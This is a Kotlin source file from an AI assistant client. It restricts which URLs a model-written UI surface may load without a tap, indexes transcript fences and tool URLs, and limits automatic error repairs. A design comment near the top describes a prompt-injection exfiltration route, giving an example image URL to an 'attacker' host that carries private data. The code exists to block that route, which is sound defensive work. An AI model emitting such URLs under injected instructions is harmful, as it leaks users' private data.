package app.pi.protocol.a2ui

import app.pi.protocol.AssistantText
import app.pi.protocol.HookMessage
import app.pi.protocol.ToolCall
import app.pi.protocol.TranscriptItem
import java.net.URI

/**
 * D13: a surface is written by a model that reads untrusted text, so nothing in it may
 * reach the network unless the owner taps it, or the exact URL already arrived in a tool
 * result of this session (a search thumbnail, say). That closes the route where injected
 * text makes the model draw `https://attacker/?q=<private data>` as an image.
 */
object A2uiOutbound {
    /** True when an Image may load [url] without a tap. Exact match only: no prefix, no host rule. */
    fun autoLoads(url: String, toolUrls: Set<String>): Boolean {
        val u = url.trim()
        return u.startsWith("https://", ignoreCase = true) && u in toolUrls
    }

    /** The host shown on a tap-to-load placeholder and before a link opens; null when [url] is not http(s). */
    fun host(url: String): String? = runCatching { URI(url.trim()) }.getOrNull()
        ?.takeIf { it.scheme.equals("https", true) || it.scheme.equals("http", true) }
        ?.host?.takeIf { it.isNotBlank() }

    /** Every http(s) URL in [text], as written (trailing punctuation and JSON quoting removed). */
    fun urlsIn(text: String): Sequence<String> =
        URL.findAll(text).map { match ->
            val url = match.value.trimEnd('.', ',', ']', '}', '"', '\'', ';', '\\')
            val unmatched = url.count { it == ')' } - url.count { it == '(' }
            url.dropLast(unmatched.coerceIn(0, url.length - url.trimEnd(')').length))
        }

    private val URL = Regex("https?://[^\\s\"'<>`\\\\]+")
}

/**
 * Everything the A2UI layer needs from a transcript, computed incrementally: the `a2ui`
 * fences in order, the action receipts, and the URLs tool results returned.
 *
 * While an answer streams only the last item changes, so each item's projection is cached
 * by its text and rebuilt only when that text changes.
 */
class A2uiTranscriptIndex {
    private data class Cached(val text: String, val fences: List<A2uiFenceSource>, val urls: List<String>)

    private val cache = HashMap<String, Cached>()

    data class Projection(
        val fences: List<A2uiFenceSource>,
        val receipts: A2uiReceiptBook,
        val toolUrls: Set<String>,
        /** Item key → its fence sources, for matching a drawn fence to its key. */
        val fencesByItem: Map<String, List<A2uiFenceSource>>,
    )

    fun project(items: List<TranscriptItem>): Projection {
        val fences = ArrayList<A2uiFenceSource>()
        val byItem = LinkedHashMap<String, List<A2uiFenceSource>>()
        val receipts = ArrayList<A2uiActions.Receipt>()
        val urls = LinkedHashSet<String>()
        val seen = HashSet<String>(items.size)
        for (item in items) {
            when (item) {
                is AssistantText -> {
                    seen += item.key
                    val c = cached(item.key, item.text) { text ->
                        A2uiFenceScan.scan(text).map { A2uiFenceSource("${item.key}#${it.index}", it.body, it.closed) }
                    }
                    if (c.fences.isNotEmpty()) {
                        fences += c.fences
                        byItem[item.key] = c.fences
                    }
                }
                is ToolCall -> {
                    seen += item.key
                    val c = cached(item.key, item.output, urlsOnly = true) { emptyList() }
                    urls += c.urls
                }
                is HookMessage -> if (item.customType == A2uiActions.ACTION_TYPE) {
                    A2uiActions.receipt(item.key, item.details)?.let { receipts += it }
                }
                else -> Unit
            }
        }
        if (cache.size > seen.size * 2 + 64) cache.keys.retainAll(seen)
        return Projection(fences, A2uiReceiptBook(receipts), urls, byItem)
    }

    private inline fun cached(
        key: String,
        text: String,
        urlsOnly: Boolean = false,
        fences: (String) -> List<A2uiFenceSource>,
    ): Cached {
        val hit = cache[key]
        if (hit != null && (hit.text === text || hit.text == text)) return hit
        val made = Cached(
            text = text,
            fences = if (urlsOnly) emptyList() else fences(text),
            urls = if (urlsOnly) A2uiOutbound.urlsIn(text).toList() else emptyList(),
        )
        cache[key] = made
        return made
    }

    fun clear() = cache.clear()
}

/**
 * D7's repair budget: at most [A2uiErrors.MAX_AUTOMATIC] automatic `a2ui.error`s per surface
 * (or per fence, when no surface could be named), and only for fences that failed while this
 * client watched them stream. A failure read back from history never sends anything by
 * itself; it offers "Try again" instead.
 */
class A2uiRepairBudget(private val max: Int = A2uiErrors.MAX_AUTOMATIC) {
    private val spent = HashMap<String, Int>()
    private val reported = HashSet<String>()

    /** The attempt number to send for [problem] in [fenceKey], or null when nothing should be sent. */
    fun next(fenceKey: String, problem: A2uiProblem): Int? {
        val subject = problem.surfaceId ?: "fence:$fenceKey"
        if (!reported.add("$fenceKey|$subject")) return null
        val used = spent[subject] ?: 0
        if (used >= max) return null
        spent[subject] = used + 1
        return used + 1
    }

    /** Attempts already used for [subject] (a surface id). */
    fun used(subject: String): Int = spent[subject] ?: 0

    /** True when automatic repair is exhausted for [subject]; the card then offers "Try again". */
    fun exhausted(subject: String): Boolean = used(subject) >= max

    /** The owner tapped "Try again": one more attempt, outside the automatic budget. */
    fun manual(subject: String) {
        spent[subject] = (spent[subject] ?: 0) + 1
    }

    fun clear() {
        spent.clear()
        reported.clear()
    }
}
